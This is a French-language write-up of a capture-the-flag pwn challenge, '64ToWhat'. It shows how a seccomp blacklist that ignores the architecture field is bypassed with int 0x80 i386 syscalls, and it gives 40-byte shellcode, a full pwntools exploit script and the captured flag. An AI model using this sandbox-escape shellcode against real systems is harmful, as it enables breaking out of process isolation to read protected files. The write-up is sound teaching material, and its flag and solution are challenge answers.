# 64ToWhat — Pwn (id 90, docker)

> *One shellcode to rule them all.*  
> *The flag is in `flag.txt`.*

Le challenge se joue sur une instance Docker à lancer via l'API (`challenge_id: 90`). Une fois l'instance obtenue, on nous donnait l'hôte `imwtgphbw7oybhi1386g4n-pwn-64towhat.instances.bsides.shellmates.club:443` avec `conn_type: tcp`, et l'archive `dist.zip` contenait `main.c` ainsi que le binaire `chall`. Le programme lit 40 octets de shellcode, installe un filtre seccomp, puis saute dans notre code. Mission : lire `flag.txt` alors que les appels système classiques sont bloqués.

## Une page RWX et quarante octets

Le code du binaire est court et sans détour :

```c
#define CODE    0x40404000
#define PAGE    0x1000
#define SC_SIZE 0x28

unsigned char *code = mmap((void *)CODE, PAGE, PROT_READ | PROT_WRITE | PROT_EXEC,
                           MAP_PRIVATE | MAP_ANONYMOUS | MAP_FIXED, -1, 0);
printf("Shellcode: ");
if (read(0, code, SC_SIZE) <= 0) exit(1);

sandbox();
((void (*)(void))code)();
```

Trois choses sont à retenir : la page de code est mappée en RWX à l'adresse fixe `0x40404000`, on dispose d'au plus `0x28` = **40 octets** de shellcode, et le filtre seccomp est appliqué juste avant le saut dans la page.

## Un filtre seccomp qui ne regarde que le numéro

Le filtre construit une liste noire de numéros d'appels système :

```c
struct sock_filter filter[] = {
    BPF_STMT(BPF_LD | BPF_W | BPF_ABS, offsetof(struct seccomp_data, nr)),
    BPF_JUMP(BPF_JMP | BPF_JGE | BPF_K, 0x40000000, 0, 1),   /* no x32 ABI */
    BPF_STMT(BPF_RET | BPF_K, SECCOMP_RET_KILL_PROCESS),
    DENY(0), DENY(17), DENY(19), DENY(295), ... // read, pread64, readv, ...
    DENY(2), DENY(257), DENY(437), ...          // open, openat, openat2, ...
    DENY(59), DENY(322), ...                    // execve, execveat
    DENY(56), DENY(435), DENY(57), DENY(58), ... // clone, fork, vfork
    DENY(101), DENY(157), DENY(158), ...        // ptrace, prctl, arch_prctl
    ...
    BPF_STMT(BPF_RET | BPF_K, SECCOMP_RET_ALLOW),
};
```

La macro `DENY(n)` génère une comparaison puis un retour immédiat :

```c
BPF_JUMP(BPF_JMP | BPF_JEQ | BPF_K, nr, 0, 1),
BPF_STMT(BPF_RET | BPF_K, SECCOMP_RET_KILL_PROCESS)
```

Autrement dit, si le numéro d'appel vaut `nr`, on saute sur `KILL_PROCESS`, sinon on saute la ligne suivante et on continue. Le filtre :

1. charge `seccomp_data.nr` ;
2. tue si `nr >= 0x40000000` (blocage de l'ABI x32 qui utilise ce bit) ;
3. tue pour une liste de numéros x86_64 (`read=0`, `open=2`, `execve=59`, etc.) ;
4. autorise tout le reste avec `SECCOMP_RET_ALLOW`.

Le point faible est net : **le filtre ne vérifie jamais `seccomp_data.arch`** et ne liste que des numéros de l'ABI **x86_64**. Tout le reste de la table des appels système lui échappe.

## Passer par l'ABI i386 avec `int 0x80`

Depuis un processus 64 bits, l'instruction `int 0x80` déclenche l'ancien mécanisme d'appel système **i386 32 bits**. Le noyau utilise alors la table des numéros 32 bits, et `seccomp_data.nr` contient ce numéro 32 bits. Or les numéros diffèrent complètement de ceux de x86_64 :

| Appel voulu | Numéro x86_64 (bloqué ?) | Numéro i386 (`int 0x80`) |
|-------------|--------------------------|--------------------------|
| `open`      | 2 (bloqué)               | **5** (autorisé : c'est `fstat` en 64 bits) |
| `read`      | 0 (bloqué)               | **3** (autorisé : `close` en 64 bits) |
| `write`     | 1 (autorisé)             | **4** (autorisé : `stat` en 64 bits) |
| `sendfile`  | 40 (autorisé)            | **187** (autorisé) |

Le test `nr >= 0x40000000` ne gêne pas (5, 3 et 187 sont petits) et aucun de ces numéros n'apparaît dans les `DENY(...)`. On peut donc ouvrir et lire le fichier via `int 0x80`.

Il reste une contrainte de taille : en ABI i386, les arguments sont des registres 32 bits (`ebx`, `ecx`, `edx`, `esi`). Les adresses de la pile (`0x7fff...`) ou de la libc ne tiennent pas dans 32 bits et seraient tronquées. Heureusement, notre page de code est justement mappée à `0x40404000`, une adresse 32 bits valide et accessible en lecture, écriture et exécution. On peut donc y placer la chaîne `"flag.txt"` à l'offset 32, soit `0x40404020`.

## Construire le shellcode au bit près

Le budget est de 40 octets pile, chaîne comprise. On place le code sur 32 octets puis `"flag.txt"` sur 8 octets à l'offset 32. La page étant `mmap`ée anonyme, elle est remplie de zéros : l'octet juste après nos 40 octets vaut déjà `0`, donc la chaîne est terminée par un NUL sans qu'on ait à l'envoyer.

```asm
; --- open("flag.txt", O_RDONLY) via i386 ---
push 5
pop  rax              ; eax = 5 (SYS_open i386)
mov  ebx, 0x40404020  ; pointeur vers "flag.txt"
xor  ecx, ecx         ; flags = O_RDONLY
xor  edx, edx         ; mode = 0
int  0x80             ; eax = fd

; --- sendfile(1, fd, NULL, 0x100) via i386 ---
mov  ecx, eax         ; ecx = fd d'entrée
push 1
pop  rbx              ; ebx = 1 (stdout)
xor  edx, edx         ; offset = NULL (utilise la position du fichier)
mov  esi, 0x100       ; count = 256 octets
xor  eax, eax
mov  al, 0xbb         ; eax = 187 (SYS_sendfile i386)
int  0x80

; --- données à l'offset 32 (0x40404020) ---
db "flag.txt"
```

Le décompte des octets tombe juste :

| Instruction                          | Octets |
|--------------------------------------|--------|
| `push 5; pop rax`                    | 3      |
| `mov ebx, 0x40404020`                | 5      |
| `xor ecx, ecx`                       | 2      |
| `xor edx, edx`                       | 2      |
| `int 0x80`                           | 2      |
| `mov ecx, eax`                       | 2      |
| `push 1; pop rbx`                    | 3      |
| `xor edx, edx`                       | 2      |
| `mov esi, 0x100`                     | 5      |
| `xor eax, eax; mov al, 0xbb`         | 4      |
| `int 0x80`                           | 2      |
| **Total code**                       | **32** |
| `"flag.txt"`                         | 8      |
| **Total**                            | **40** |

Après le `sendfile`, l'exécution continue dans les octets de `"flag.txt"` et le programme plante (SIGSEGV), mais ce n'est pas grave : `stdout` est non bufferisé (`setvbuf(stdout, NULL, _IONBF, 0)`) et le flag a déjà été envoyé.

## Le script complet

```python
#!/usr/bin/env python3
"""
Exploit 64ToWhat (pwn, BSides Algiers 2k26) — contournement seccomp par int 0x80.

Le filtre seccomp blackliste les numéros de syscall x86_64 (open=2, read=0, ...)
mais ne vérifie pas seccomp_data.arch. En passant par l'ABI 32 bits (int 0x80),
open devient 5, read devient 3, sendfile devient 187 : aucun n'est bloqué.

Usage:
  python3 solve.py local
  python3 solve.py <host>:443 tls
"""
from pwn import *
import sys, os

context.arch = 'amd64'
context.log_level = 'info'

# Page RWX à 0x40404000 (CODE). Le code fait 32 octets et "flag.txt" est placé
# à l'offset 32 (0x40404020), soit 40 octets au total (SC_SIZE).
sc  = b'\x6a\x05\x58'                 # push 5; pop rax           (i386 SYS_open = 5)
sc += b'\xbb\x20\x40\x40\x40'         # mov ebx, 0x40404020       ("flag.txt")
sc += b'\x31\xc9'                     # xor ecx, ecx              (O_RDONLY)
sc += b'\x31\xd2'                     # xor edx, edx
sc += b'\xcd\x80'                     # int 0x80                  open()
sc += b'\x89\xc1'                     # mov ecx, eax              (fd)
sc += b'\x6a\x01\x5b'                 # push 1; pop rbx           (stdout)
sc += b'\x31\xd2'                     # xor edx, edx              (offset = NULL)
sc += b'\xbe\x00\x01\x00\x00'         # mov esi, 0x100            (count)
sc += b'\x31\xc0\xb0\xbb'             # xor eax, eax; mov al, 0xbb (i386 SYS_sendfile = 187)
sc += b'\xcd\x80'                     # int 0x80                  sendfile()
sc += b'flag.txt'                      # offset 32 -> 0x40404020
assert len(sc) == 40, len(sc)


def main():
    target = sys.argv[1] if len(sys.argv) > 1 else 'local'
    tls = len(sys.argv) > 2 and sys.argv[2] == 'tls'
    if target == 'local':
        p = process(['./chall'], cwd=os.path.dirname(os.path.abspath(__file__)))
    else:
        host, port = target.rsplit(':', 1)
        # L'instance Docker expose du TLS sur le port 443 (conn_type tcp).
        p = remote(host, int(port), ssl=tls)
    p.send(sc)
    data = p.recvall(timeout=5)
    sys.stdout.write(data.decode(errors='replace'))
    p.close()


if __name__ == '__main__':
    main()
```

## Test local et instance distante

Pour l'instance Docker, il faut d'abord la lancer :

```bash
python3 ctfd_client.py POST /api/v1/container '{"challenge_id":90}'
python3 ctfd_client.py GET '/api/v1/docker_status?challenge_id=90'
```

La réponse indique `host`, `port: 443`, `conn_type: tcp`. Le port 443 est en pratique exposé en TLS : on s'y connecte avec `ncat --ssl-verify <host> 443` ou avec pwntools via `remote(host, 443, ssl=True)`.

Avec un `flag.txt` factice en local :

```text
$ python3 solve.py local
Shellcode: shellmates{LOCAL_64}
```

Contre l'instance Docker (TLS sur le port 443) :

```text
$ python3 solve.py imwtgphbw7oybhi1386g4n-pwn-64towhat.instances.bsides.shellmates.club:443 tls
...
Shellcode: shellmates{r3tf_t0_0x23_0ld_sch00l_sysc4lls}
```

## Le flag

```text
shellmates{r3tf_t0_0x23_0ld_sch00l_sysc4lls}
```
